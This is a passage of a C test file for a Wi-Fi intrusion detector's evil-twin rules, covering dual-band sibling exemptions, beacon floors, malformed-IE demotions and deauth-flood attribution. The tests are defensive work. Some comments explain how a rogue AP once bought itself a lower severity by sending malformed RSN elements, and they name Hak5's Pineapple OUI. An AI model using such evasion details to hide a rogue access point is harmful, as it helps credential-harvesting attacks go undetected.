    no_inventory();
}

/* ── The weak/strong branch's own guards (#232) ────────────
 *
 * The field report: three CRIT rows at 85 % in a day on the Beta-Site
 * sensor, every one a "WEP" BSS built from a single far beacon that had
 * the Privacy bit set and no RSN IE that parsed, beside the WPA2 radio
 * of the same dual-band car hotspot on the other band. The branch
 * started at TWIN_W_WEAK_CLONE and went CRIT on anything that reached
 * it: no beacon floor, no fuzz-counter check, and none of #188's
 * sibling context, which the same-security branch below has had since
 * 2026-11-12.
 *
 * As with the #188 block above, each test holds ONE guard responsible,
 * because they overlap on the field shape. The mutation run against
 * each is named in its comment (all 2026-11-20).
 *
 * `twin_heard` is what makes the beacon floor reachable at all:
 * add_beacon() leaves frame_count 0, which is the table's "unseen" and
 * so "cannot say", never a shortfall — the convention twin_ap_faint
 * already followed and the reason the ~40 older weak/strong tests in
 * this file are untouched by the floor. */
static void twin_heard(sloth_state_t *s, int idx, int frames) {
    s->beacon_aps[idx].frame_count = frames;
}

/* The field shape, end to end: a locally administered 5 GHz BSSID one
 * octet from its 2.4 GHz sibling, same SSID, heard once at -86 dBm and
 * labelled WEP, next to the sibling's steady WPA2.
 *
 * Over-determined on purpose — this is the row the issue was filed on,
 * and the sibling test, the beacon floor and (once the counters are
 * seeded) the malformed-IE test each excuse it alone. It went red with
 * ALL THREE demotions deleted from rule_evil_twin (CRIT at 85 %,
 * "suspected impersonation"), which is the claim it makes: not that any
 * one guard holds, but that this row is no longer CRIT. The three
 * blocks below isolate the guards. */
static void test_twin_weak_single_beacon_band_sibling_is_not_crit(void) {
    time_t t0 = time(NULL) - 900;
    /* Locally administered, differing only in the last octet, as the
     * two bands of one car hotspot number themselves. */
    uint8_t r5[6]  = {0xc2,0x4a,0x19,0x7b,0x0d,0x80};
    uint8_t r24[6] = {0xc2,0x4a,0x19,0x7b,0x0d,0x81};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CarHotspot", r5,  "WEP");    /* Privacy-only, one frame */
    add_beacon(&s, "CarHotspot", r24, "WPA2");
    twin_radio(&s, 0, 149, t0 + 2, 0x1111u);
    twin_radio(&s, 1,   4, t0,     0x2222u);
    s.beacon_aps[0].signal_dbm = -86;
    twin_heard(&s, 0, 1);
    twin_heard(&s, 1, 4000);
    alerts_update(&s);

    /* Not withdrawn — the split is still reported, on the
     * inventory-approved precedent. Demoted, relabelled, and at the
     * 20 % mute line rather than 85 %. */
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT_EQ(s.alerts[idx].confidence, 20);
    ASSERT(strstr(s.alerts[idx].detail, "suspected impersonation") == NULL);
}

/* The sibling test alone. Both halves heard in earnest and clean, so
 * the beacon floor and the malformed-IE test have nothing to say; the
 * only thing left is "that is one box on two bands".
 *
 * Mutation: twin_pair_is_sibling() returning 0 — CRIT at 85 %,
 * "suspected impersonation". */
static void test_twin_weak_band_sibling_alone_is_not_crit(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t r5[6]  = {0xc2,0x4a,0x19,0x7b,0x0d,0x80};
    uint8_t r24[6] = {0xc2,0x4a,0x19,0x7b,0x0d,0x81};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CarHotspot", r5,  "WEP");
    add_beacon(&s, "CarHotspot", r24, "WPA2");
    twin_radio(&s, 0, 149, t0 + 2, 0x1111u);
    twin_radio(&s, 1,   4, t0,     0x2222u);
    twin_heard(&s, 0, 4000);      /* heard all session, enc never upgraded */
    twin_heard(&s, 1, 4000);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT_EQ(s.alerts[idx].confidence, 20);
    ASSERT(strstr(s.alerts[idx].detail, "dual-band sibling") != NULL);

    /* The sibling test is a bound, not a formality: the same two
     * addresses on ONE band are two transmitters as far as address
     * arithmetic can tell, so the row is CRIT again. This half is what
     * fails if the band condition is dropped and everything adjacent
     * becomes a sibling. */
    alerts_clear();
    static sloth_state_t t; seed_state(&t);
    add_beacon(&t, "CarHotspot", r5,  "WEP");
    add_beacon(&t, "CarHotspot", r24, "WPA2");
    twin_radio(&t, 0, 149, t0 + 2, 0x1111u);
    twin_radio(&t, 1, 153, t0,     0x2222u);
    twin_heard(&t, 0, 4000);
    twin_heard(&t, 1, 4000);
    alerts_update(&t);
    int jdx = find_alert(&t, ALERT_TYPE_EVIL_TWIN);
    ASSERT(jdx >= 0);
    ASSERT_EQ((int)t.alerts[jdx].sev, (int)ALERT_SEV_CRIT);
}

/* The beacon floor alone. Two unrelated vendors, one band, so no
 * sibling and no band excuse — the weak side has simply not been heard
 * often enough for its label to have been read twice.
 *
 * Mutation: `unread == TWIN_ENC_UNSEEN` forced to 0 in rule_evil_twin —
 * CRIT at 85 %. A second, narrower one that models the threshold rather
 * than the call site: `<` to `<=` in twin_ap_few_beacons leaves this
 * test green and reddens the boundary half below, which is the point of
 * having both halves. */
static void test_twin_weak_side_needs_the_beacon_floor(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t weak[6]   = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    uint8_t strong[6] = {0xa8,0xbb,0xcc,0x44,0x55,0x66};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "Office", weak,   "WEP");
    add_beacon(&s, "Office", strong, "WPA2");
    twin_radio(&s, 0, 6, t0 + 600, 0x1111u);   /* same band, no sibling */
    twin_radio(&s, 1, 6, t0,       0x2222u);
    twin_heard(&s, 0, (int)tune_val(TUNE_TWIN_CRIT_MIN_BEACONS) - 1);
    twin_heard(&s, 1, 4000);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    /* 30, not the sibling tests' 20: two vendors on one band bring
     * TWIN_W_DIFF_OUI and a vendor-IE mismatch, so the base is
     * clamp(85 + 20 + 35) = 95 and the deduction is off that. The
     * figure the deduction aims at is the 20 a bare weak/strong pair
     * lands on; a pair that also disagrees about its vendor stays above
     * it, which is the right order. */
    ASSERT_EQ(s.alerts[idx].confidence, 95 - TWIN_C_WEAK_UNPROVEN);
    ASSERT(strstr(s.alerts[idx].detail, "single weak beacon") != NULL);

    /* One more beacon and the label has been read: CRIT, at the
     * undeducted 95. The floor is `twin.crit_min_beacons`, the knob
     * #188 added, not a second number — so this pair of halves also
     * pins which knob is read. */
    alerts_clear();
    static sloth_state_t t; seed_state(&t);
    add_beacon(&t, "Office", weak,   "WEP");
    add_beacon(&t, "Office", strong, "WPA2");
    twin_radio(&t, 0, 6, t0 + 600, 0x1111u);
    twin_radio(&t, 1, 6, t0,       0x2222u);
    twin_heard(&t, 0, (int)tune_val(TUNE_TWIN_CRIT_MIN_BEACONS));
    twin_heard(&t, 1, 4000);
    alerts_update(&t);
    int jdx = find_alert(&t, ALERT_TYPE_EVIL_TWIN);
    ASSERT(jdx >= 0);
    ASSERT_EQ((int)t.alerts[jdx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ(t.alerts[jdx].confidence, 95);
}

/* The malformed-IE test alone. The weak side is heard in earnest, on
 * its own band and its own vendor's address — but one of its beacons
 * carried an RSN IE cut short, which is precisely what the Privacy-only
 * "WEP" arm of beacon_parse_ies answers to. The whole accusation rests
 * on a label read off a frame sloth could not finish parsing.
 *
 * Mutation: the `fuzz_truncated_rsn || fuzz_ie_overruns` test dropped
 * from twin_weak_enc_unread() — CRIT at 85 % in both halves. */
static void test_twin_weak_side_malformed_ies_are_not_crit(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t weak[6]   = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    uint8_t strong[6] = {0xa8,0xbb,0xcc,0x44,0x55,0x66};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "Office", weak,   "WEP");
    add_beacon(&s, "Office", strong, "WPA2");
    twin_radio(&s, 0, 6, t0 + 600, 0x1111u);
    twin_radio(&s, 1, 6, t0,       0x2222u);
    twin_heard(&s, 0, 4000);
    twin_heard(&s, 1, 4000);
    s.beacon_aps[0].fuzz_truncated_rsn = 1;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    /* Two vendors on one band, so the base is 95 — see the arithmetic
     * at test_twin_weak_side_needs_the_beacon_floor. */
    ASSERT_EQ(s.alerts[idx].confidence, 95 - TWIN_C_WEAK_UNPROVEN);
    ASSERT(strstr(s.alerts[idx].detail, "IEs malformed") != NULL);

    /* An IE overrun says the same thing a different way: the element
     * list stopped early, so an RSN IE after the stop was never
     * reached. Same verdict. */
    alerts_clear();
    static sloth_state_t t; seed_state(&t);
    add_beacon(&t, "Office", weak,   "WEP");
    add_beacon(&t, "Office", strong, "WPA2");
    twin_radio(&t, 0, 6, t0 + 600, 0x1111u);
    twin_radio(&t, 1, 6, t0,       0x2222u);
    twin_heard(&t, 0, 4000);
    twin_heard(&t, 1, 4000);
    t.beacon_aps[0].fuzz_ie_overruns = 1;
    alerts_update(&t);
    int jdx = find_alert(&t, ALERT_TYPE_EVIL_TWIN);
    ASSERT(jdx >= 0);
    ASSERT_EQ((int)t.alerts[jdx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(t.alerts[jdx].detail, "IEs malformed") != NULL);
}

/* The regression guard the issue asks for, and the reason the three
 * guards above are demotions and not suppressors: the real case must
 * still be CRIT. An unrelated vendor's BSSID, on its own band, heard
 * steadily on clean beacons, advertising OPEN or WEP under a protected
 * SSID is the classic credential-harvesting clone and nothing here
 * excuses it.
 *
 * No mutation: this asserts presence, not absence. It is the half that
 * fails if any of the three guards is written as `continue` instead of
 * a demotion, or if the beacon floor is read off the wrong half. */
static void test_twin_weak_clone_heard_in_earnest_is_still_crit(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t strong[6] = {0xa8,0xbb,0xcc,0x44,0x55,0x66};
    const char *weak_encs[2] = { "OPEN", "WEP" };

    for (int k = 0; k < 2; k++) {
        uint8_t rogue[6] = {0x3c,0x52,0xa1,0x01,0x02,(uint8_t)(0x10 + k)};
        alerts_clear();
        static sloth_state_t s; seed_state(&s);
        add_beacon(&s, "CorpWiFi", rogue,  weak_encs[k]);
        add_beacon(&s, "CorpWiFi", strong, "WPA2");
        twin_radio(&s, 0, 6, t0 + 600, 0x1111u);
        twin_radio(&s, 1, 6, t0,       0x2222u);
        twin_heard(&s, 0, 3000);
        twin_heard(&s, 1, 4000);
        alerts_update(&s);
        int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
        ASSERT(idx >= 0);
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[idx].detail, "suspected impersonation") != NULL);
    }
}

/* The malformed-IE excuse is WEP's alone. An OPEN label comes from a
 * frame whose Privacy bit was clear, and an AP that runs an RSNA sets
 * that bit (IEEE 802.11-2020 9.4.1.4), so a lost or cut-short RSN IE on
 * a protected AP reads WEP, never OPEN: no malformation explains an
 * OPEN half. Excusing it anyway handed the classic credential-harvesting
 * clone a severity lever, because the counters are the transmitter's
 * to set: one tag-48 element of length 3, or one element whose length
 * runs past the frame, in an OPEN clone's beacons took it from CRIT to
 * WARN at 30 %.
 *
 * Mutation: the `enc == WEP` condition dropped from
 * twin_weak_enc_unread() (the code as #232 shipped it) - WARN, "IEs
 * malformed", in both halves (2026-11-20). */
static void test_twin_open_clone_cannot_buy_a_demotion_with_bad_ies(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t rogue[6]  = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    uint8_t victim[6] = {0xa8,0xbb,0xcc,0x44,0x55,0x66};

    for (int k = 0; k < 2; k++) {
        alerts_clear();
        static sloth_state_t s; seed_state(&s);
        add_beacon(&s, "CorpWiFi", rogue,  "OPEN");
        add_beacon(&s, "CorpWiFi", victim, "WPA2");
        twin_radio(&s, 0, 6, t0 + 600, 0x1111u);
        twin_radio(&s, 1, 6, t0,       0x2222u);
        twin_heard(&s, 0, 3000);
        twin_heard(&s, 1, 4000);
        if (k == 0) s.beacon_aps[0].fuzz_truncated_rsn = 1;
        else        s.beacon_aps[0].fuzz_ie_overruns   = 1;
        alerts_update(&s);
        int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
        ASSERT(idx >= 0);
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[idx].detail, "suspected impersonation") != NULL);
        ASSERT(strstr(s.alerts[idx].detail, "IEs malformed") == NULL);
    }
}

/* A hard signal is exempt from the two enc demotions, the same
 * exemption #188's confidence gate grants and for the same reason: a
 * gate an attacker can advertise its way under is a severity lever. A
 * Pineapple that beacons a WEP clone once, on malformed IEs, is still a
 * Pineapple.
 *
 * Not a sibling pair, and it could not usefully be one: the sibling
 * return in twin_evidence_score clears attacker_oui and never sets
 * `hard`, so for one device's two radios the only hard signal reachable
 * at all is an inventory mismatch. The exemption that does work on this
 * branch is the one over the two enc tests, and this is it.
 *
 * Mutation: `!ev.hard &&` deleted from the two enc demotion arms — WARN
 * at 20 %, and the row stops naming the pair as an impersonation. */
static void test_twin_weak_hard_signal_survives_the_new_guards(void) {
    time_t t0 = time(NULL) - 900;
    /* Hak5's 00:13:37 vanity OUI, so ev.attacker_oui and ev.hard are
     * set. Same band and three differing leading octets, so neither the
     * sibling test nor the band rule is in play. */
    uint8_t rogue[6]  = {0x00,0x13,0x37,0x7b,0x0d,0x80};
    uint8_t victim[6] = {0xa8,0xbb,0xcc,0x44,0x55,0x66};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CorpWiFi", rogue,  "WEP");
    add_beacon(&s, "CorpWiFi", victim, "WPA2");
    twin_radio(&s, 0, 6, t0 + 600, 0x1111u);
    twin_radio(&s, 1, 6, t0,       0x2222u);
    twin_heard(&s, 0, 1);                      /* one beacon */
    s.beacon_aps[0].fuzz_truncated_rsn = 1;    /* and it was malformed */
    twin_heard(&s, 1, 4000);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "suspected impersonation") != NULL);
}

/* ── The chain rule asks the same question (#188, ruling 4a) ──
 *
 * rule_evil_twin_attack_chain names "the other half" of a flooded
 * BSSID as the rogue at CRIT and taints it. It compared the first
 * three bytes of any two addresses and had no sibling test, so a
 * deauth flood against one radio of a dual-band device named the
 * device's other radio. It now takes its pair from
 * twin_evidence_score(), keeping one rule of its own: two globally
 * administered addresses with one OUI are the deployment's next AP.
 *
 * The four chain tests further up (a8:bb:cc against 11:22:33, both
 * globally administered, one band, no first_seen) are the true
 * positive and pass unchanged; no fixture there needed correcting. */

static int chain_alert(const sloth_state_t *s) {
    for (int k = 0; k < s->alert_count; k++)
        if (s->alerts[k].type == ALERT_TYPE_EVIL_TWIN &&
            strstr(s->alerts[k].key, "twin-chain:") != NULL)
            return k;
    return -1;
}

/* A deauth flood whose threshold was last met this second. */
static void chain_flood(sloth_state_t *s, const uint8_t bssid[6]) {
    uint8_t client[6] = {0x99,0x99,0x99,0x99,0x99,0x99};
    add_deauth_flood_full(s, client, bssid, 7, 20);
    s->deauth_victims[s->deauth_victim_count - 1].flood_last = time(NULL);
}

/* A flood against one radio of a dual-band device does not make the
 * other radio a rogue, and does not taint it.
 *
 * First a pair the old rule let through on its OUI test: adjacent
 * addresses in two neighbouring vendor blocks, 2.4 and 5 GHz, heard two
 * seconds apart. Then the vehicle hotspot of the issue (02:24:a5 and
 * 02:49:a5, locally administered), inside the sibling window and ten
 * minutes outside it, where only "a locally administered address has
 * no OUI" is left to keep it quiet.
 *
 * Mutations (2026-11-11), each red here:
 *   - the twin_evidence_score() test removed from the chain rule: all
 *     three no-alert blocks (a chain CRIT, and the other radio tainted);
 *   - the sibling test off (ev.sibling forced to 0 in the scorer): the
 *     first block only. The hotspot inside the window is excused twice,
 *     by the sibling test and by the U/L bit, and stayed quiet;
 *   - bssid_is_laa() returning 0: the third block only (the hotspot's
 *     bytes read as two vendors again; inside the window the sibling
 *     test still excuses it), and block 1 of the next test;
 *   - the rule as it was before 4a (one unconditional three-byte
 *     compare, no scorer): all three blocks.
 * The control at the end is the sibling window being a bound: the first
 * pair heard a minute apart is two transmitters and is named. */
static void test_twin_chain_does_not_name_a_devices_own_radio(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t r24[6] = {0x28,0x25,0x5f,0x10,0x20,0x14};
    uint8_t r5[6]  = {0x28,0x25,0x60,0x10,0x20,0x1c};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "HomeNet", r24, "WPA2");
    add_beacon(&s, "HomeNet", r5,  "WPA2");
    twin_radio(&s, 0,   6, t0,     0x1111u);
    twin_radio(&s, 1, 157, t0 + 2, 0x2222u);
    chain_flood(&s, r24);
    alerts_update(&s);
    ASSERT_EQ(chain_alert(&s), -1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(r5), 0);
    ASSERT_EQ(evil_twin_bssid_is_tainted(r24), 0);
    /* The flood itself is still reported. */
    ASSERT(find_alert(&s, ALERT_TYPE_DEAUTH_FLOOD) >= 0);

    uint8_t g24[6] = {0x02,0x24,0xa5,0x5a,0x10,0x01};
    uint8_t g5[6]  = {0x02,0x49,0xa5,0x5a,0x10,0x01};
    alerts_clear();
    static sloth_state_t g; seed_state(&g);
    add_beacon(&g, "CHEVROLET1234", g24, "WPA2");
    add_beacon(&g, "CHEVROLET1234", g5,  "WPA2");
    twin_radio(&g, 0,   6, t0,     0x1111u);
    twin_radio(&g, 1, 149, t0 + 2, 0x2222u);
    chain_flood(&g, g5);                    /* the other direction too */
    alerts_update(&g);
    ASSERT_EQ(chain_alert(&g), -1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(g24), 0);

    alerts_clear();
    twin_radio(&g, 1, 149, t0 + 600, 0x2222u);
    alerts_update(&g);
    ASSERT_EQ(chain_alert(&g), -1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(g24), 0);
    ASSERT_EQ(find_alert(&g, ALERT_TYPE_EVIL_TWIN), -1);

    alerts_clear();
    twin_radio(&s, 1, 157, t0 + 60, 0x2222u);
    alerts_update(&s);
    int k = chain_alert(&s);
    ASSERT(k >= 0);
    if (k >= 0) ASSERT_EQ((int)s.alerts[k].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ(evil_twin_bssid_is_tainted(r5), 1);
}

/* A locally administered half: its first three bytes neither admit the
 * pair nor excuse it, and the detail says nothing about a vendor.
 *
 * Block 1: two locally administered addresses that share their first
 * three bytes, three bytes apart, one band, different vendor IEs. The
 * old rule skipped this pair as "same OUI"; it is a second transmitter
 * with evidence of its own and is named.
 * Block 2: the same two with the same vendor IEs. No evidence, so no
 * name, however the addresses read.
 * Block 3: an original on a vendor's address, the copy on a locally
 * administered one, different vendor IEs: named, the copy tainted, and
 * the tainted half is a proximity candidate like any other pair's
 * (the #189 rule and this one now agree on what a pair is).
 * Block 4: two globally administered addresses with one OUI, a mesh
 * whose nodes differ in their vendor IEs. The scorer reports that pair
 * at WARN; under a flood it is still not named, as before 4a.
 * Block 5: two radios the inventory approves both of are not each
 * other's rogue, which the old rule did not know.
 *
 * Mutations (2026-11-11), each red here:
 *   - the U/L test dropped from the OUI skip (any equal three bytes
 *     skip): block 1 (no chain alert);
 *   - the twin_evidence_score() test removed: block 2 (a chain CRIT)
 *     and block 5 (a chain CRIT, the approved AP tainted);
 *   - the same-OUI skip removed: block 4 (a chain CRIT). */
static void test_twin_chain_reads_no_oui_from_a_local_address(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t v1[6] = {0x1a,0x48,0xca,0x90,0x00,0x01};
    uint8_t v2[6] = {0x1a,0x48,0xca,0xf3,0x22,0x07};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "VW-Hotspot", v1, "WPA2");
    add_beacon(&s, "VW-Hotspot", v2, "WPA2");
    twin_radio(&s, 0,  6, t0,      0x1111u);
    twin_radio(&s, 1, 11, t0 + 60, 0x2222u);
    chain_flood(&s, v1);
    alerts_update(&s);
    int k = chain_alert(&s);
    ASSERT(k >= 0);
    if (k >= 0) {
        ASSERT_EQ((int)s.alerts[k].sev, (int)ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[k].detail,
                      "real=1a:48:ca:90:00:01 twin=1a:48:ca:f3:22:07") != NULL);
        ASSERT(strstr(s.alerts[k].detail, "OUI") == NULL);
        ASSERT(strstr(s.alerts[k].detail, "vendor") == NULL);
    }
    ASSERT_EQ(evil_twin_bssid_is_tainted(v2), 1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(v1), 0);

    alerts_clear();
    twin_radio(&s, 1, 11, t0 + 60, 0x1111u);
    alerts_update(&s);
    ASSERT_EQ(chain_alert(&s), -1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(v2), 0);

    uint8_t real[6]  = {0x00,0x11,0x22,0x33,0x44,0x55};
    uint8_t rogue[6] = {0x02,0x9a,0x3c,0x71,0x5e,0x08};
    alerts_clear();
    static sloth_state_t u; seed_state(&u);
    add_beacon(&u, "CorpWiFi", real,  "WPA2");
    add_beacon(&u, "CorpWiFi", rogue, "WPA2");
    twin_radio(&u, 0, 6, t0,      0x1111u);
    twin_radio(&u, 1, 6, t0 + 60, 0x2222u);
    u.beacon_aps[1].rssi_min_60s = -80;
    u.beacon_aps[1].rssi_max_60s = -60;
    chain_flood(&u, real);
    alerts_update(&u);
    k = chain_alert(&u);
    ASSERT(k >= 0);
    if (k >= 0) ASSERT_EQ((int)u.alerts[k].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ(evil_twin_bssid_is_tainted(rogue), 1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(real), 0);
    ASSERT(find_alert(&u, ALERT_TYPE_EVIL_TWIN_PROXIMITY) >= 0);

    uint8_t node1[6] = {0xe8,0x9c,0x25,0x10,0x20,0x30};
    uint8_t node2[6] = {0xe8,0x9c,0x25,0x77,0x41,0x9c};
    alerts_clear();
    static sloth_state_t m; seed_state(&m);
    add_beacon(&m, "HomeMesh", node1, "WPA2");
    add_beacon(&m, "HomeMesh", node2, "WPA2");
    twin_radio(&m, 0, 11, t0,      0x1111u);
    twin_radio(&m, 1, 11, t0 + 60, 0x2222u);
    chain_flood(&m, node1);
    alerts_update(&m);
    ASSERT_EQ(chain_alert(&m), -1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(node2), 0);
    /* The pair is still the scorer's WARN: the skip is the chain's. */
    ASSERT(find_alert(&m, ALERT_TYPE_EVIL_TWIN) >= 0);

    uint8_t ruckus[6] = {0xa8,0xbb,0xcc,0x00,0x11,0x22};
    uint8_t aruba[6]  = {0x11,0x22,0x33,0x44,0x55,0x66};
    ASSERT_EQ(use_inventory(INV_CORP), 1);
    alerts_clear();
    static sloth_state_t v; seed_state(&v);
    add_beacon(&v, "CorpWiFi", ruckus, "WPA2");
    add_beacon(&v, "CorpWiFi", aruba,  "WPA2");
    chain_flood(&v, ruckus);
    alerts_update(&v);
    ASSERT_EQ(chain_alert(&v), -1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(aruba), 0);
    no_inventory();
    /* Without the file the same two radios are the true positive. */
    alerts_clear();
    alerts_update(&v);
    ASSERT(chain_alert(&v) >= 0);
    ASSERT_EQ(evil_twin_bssid_is_tainted(aruba), 1);
}

/* #194, announce ahead, end to end through the real table: the copy
 * sends one beacon under the victim's name early, on 5 GHz, falls
 * silent past BEACON_AGE_SECS, and starts on the victim's band with
 * other vendor IEs ten minutes after the victim was first heard. It
 * was a return, WARN at 35 %; it is an arrival, CRIT at 55. Beside
 * it, the same announcement on the band it starts on: still a return
 * (the residual the assessment states).
 *
 * Mutation (2026-11-12): the band test removed from recall_arrival();
 * the first block read RETURN, WARN at 35. */
static void test_twin_an_announcement_as_another_radio_is_no_alibi(void) {
    uint8_t r1[6]    = {0x80,0xd0,0x4a,0x10,0x20,0x30};
    uint8_t rogue[6] = {0x02,0x9a,0x3c,0x71,0x5e,0x08};
    static sloth_state_t s;
    static beacon_rsn_t rr, rc;
    memset(&rr, 0, sizeof(rr));
    memset(&rc, 0, sizeof(rc));
    rr.fp.vendor_ies_hash = 0x1111u;
    rc.fp.vendor_ies_hash = 0x2222u;

    for (int pass = 0; pass < 2; pass++) {
        int announce_ch = pass == 0 ? 36 : 6;
        alerts_clear(); beacon_clear();
        sloth_clock_test_set(tw_mono, tw_wall);
        g_tw_wall = 1700000000;
        g_tw_mono = 5000000;

        beacon_record(r1, "Riverside", -60, 6, "WPA2", 100, &rr);
        tw_tick(5);
        beacon_record(rogue, "Riverside", -70, announce_ch, "WPA2", 100, &rc);
        for (int k = 0; k < 6; k++) {
            tw_tick(100);
            /* Two frames a step: a steadily heard original, 50 s a
             * frame, inside TWIN_STEADY_FRAME_S (#227). */
            for (int f = 0; f < 2; f++)
                beacon_record(r1, "Riverside", -60, 6, "WPA2", 100, &rr);
            seed_state(&s);
            beacon_snapshot(&s);
        }
        ASSERT_EQ(s.beacon_count, 1);

        for (int k = 0; k < TWIN_CRIT_MIN_BEACONS_DEFAULT; k++)
            beacon_record(rogue, "Riverside", -60, 6, "WPA2", 100, &rc);
        tw_tick(1);
        beacon_record(r1, "Riverside", -60, 6, "WPA2", 100, &rr);
        seed_state(&s);
        beacon_snapshot(&s);
        int i1 = tw_slot(&s, r1), i2 = tw_slot(&s, rogue);
        ASSERT(i1 >= 0 && i2 >= 0);
        if (i1 < 0 || i2 < 0) break;

        alerts_update(&s);
        int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
        ASSERT(idx >= 0);
        if (idx < 0) break;
        if (pass == 0) {
            ASSERT_EQ((int)s.beacon_aps[i2].arrival, BEACON_ARRIVAL_NEW);
            ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
            ASSERT_EQ(s.alerts[idx].confidence, 55);
            ASSERT(strstr(s.alerts[idx].detail, " +late-arrival") != NULL);
        } else {
            ASSERT_EQ((int)s.beacon_aps[i2].arrival, BEACON_ARRIVAL_RETURN);
            ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
            ASSERT_EQ(s.alerts[idx].confidence, 35);
        }
    }
    sloth_clock_test_set(NULL, NULL);
    alerts_clear(); beacon_clear();
}

/* ── The issue's field pairs, end to end (#188, 2026-11-12) ────
 *
 * Every representative pair #188 names, benign and real, through
 * alerts_update, with the worst EVIL_TWIN row (the pair rule's; the
 * chain is checked on its own key) each one leaves. The halves are
 * well heard unless the case is about being barely heard: -60 dBm and
 * 50 beacons, which no gate here reads as faint. */

/* The worst pair row's severity, -1 for none; its confidence in *conf. */
static int twin_worst(const sloth_state_t *s, int *conf) {
    int worst = -1;
    *conf = -1;
    for (int k = 0; k < s->alert_count; k++) {
        if (s->alerts[k].type != ALERT_TYPE_EVIL_TWIN) continue;
        if (strstr(s->alerts[k].key, "twin-chain:") != NULL) continue;
        if ((int)s->alerts[k].sev > worst) {
            worst = (int)s->alerts[k].sev;
            *conf = s->alerts[k].confidence;
        }
    }
    return worst;
}

typedef struct {
    const char *what, *ssid;
    uint8_t a[6], b[6];
    int ch_a, ch_b;
    int gap_s;            /* b first heard this long after a */
    uint32_t hash_a, hash_b;
    int sig_b, frames_b;  /* a is always well heard */
    int self_steer;       /* b steers a client to a, under B2 */
    int want_sev;         /* -1 none, else the worst row's severity */
    int want_conf;        /* -1 any */
} twin_case_t;

static const twin_case_t TWIN_CASES[] = {
    /* Benign: one device's radios. */
    { "residential router A, 2.4/5 GHz", "HomeNet",
      {0x28,0x25,0x5f,0x10,0x20,0x14}, {0x28,0x25,0x5f,0x10,0x20,0x1c},
      6, 157, 2, 0x1111u, 0x2222u, -60, 50, 0, -1, -1 },
    { "residential router B, :ef -> :f0 carry", "HomeNet",
      {0xc8,0xc7,0x50,0x12,0x34,0xef}, {0xc8,0xc7,0x50,0x12,0x35,0xf0},
      1, 36, 1, 0x1111u, 0x2222u, -60, 50, 0, -1, -1 },
    { "GM hotspot, complemented octets 1-2", "CHEVROLET1234",
      {0x02,0x47,0x43,0xa1,0xb2,0xc3}, {0x02,0xb8,0xbc,0xa1,0xb2,0xc3},
      6, 149, 1, 0x1111u, 0x2222u, -60, 50, 0, -1, -1 },
    { "GM hotspot, flipped nibble", "myChevrolet",
      {0x02,0x24,0xa5,0xa1,0xb2,0xc3}, {0x02,0x49,0xa5,0xa1,0xb2,0xc3},
      2, 44, 3, 0x1111u, 0x2222u, -60, 50, 0, -1, -1 },
    { "VW hotspot", "VW_WLAN",
      {0x1a,0x48,0xca,0x91,0x22,0x33}, {0x1a,0x48,0xca,0xf1,0x22,0x33},
      6, 40, 2, 0x1111u, 0x2222u, -60, 50, 0, -1, -1 },
    { "T-Mobile gateway band-steering itself", "TMOBILE-1234",
      {0x64,0x67,0x72,0x10,0x20,0xe6}, {0x64,0x67,0x72,0x10,0x20,0xe7},
      6, 6, 0, 0x1111u, 0x1111u, -60, 50, 1, -1, -1 },
    /* Benign: two devices meant to be there. */
    { "same-OUI mesh nodes, one channel", "ASUS-Mesh",
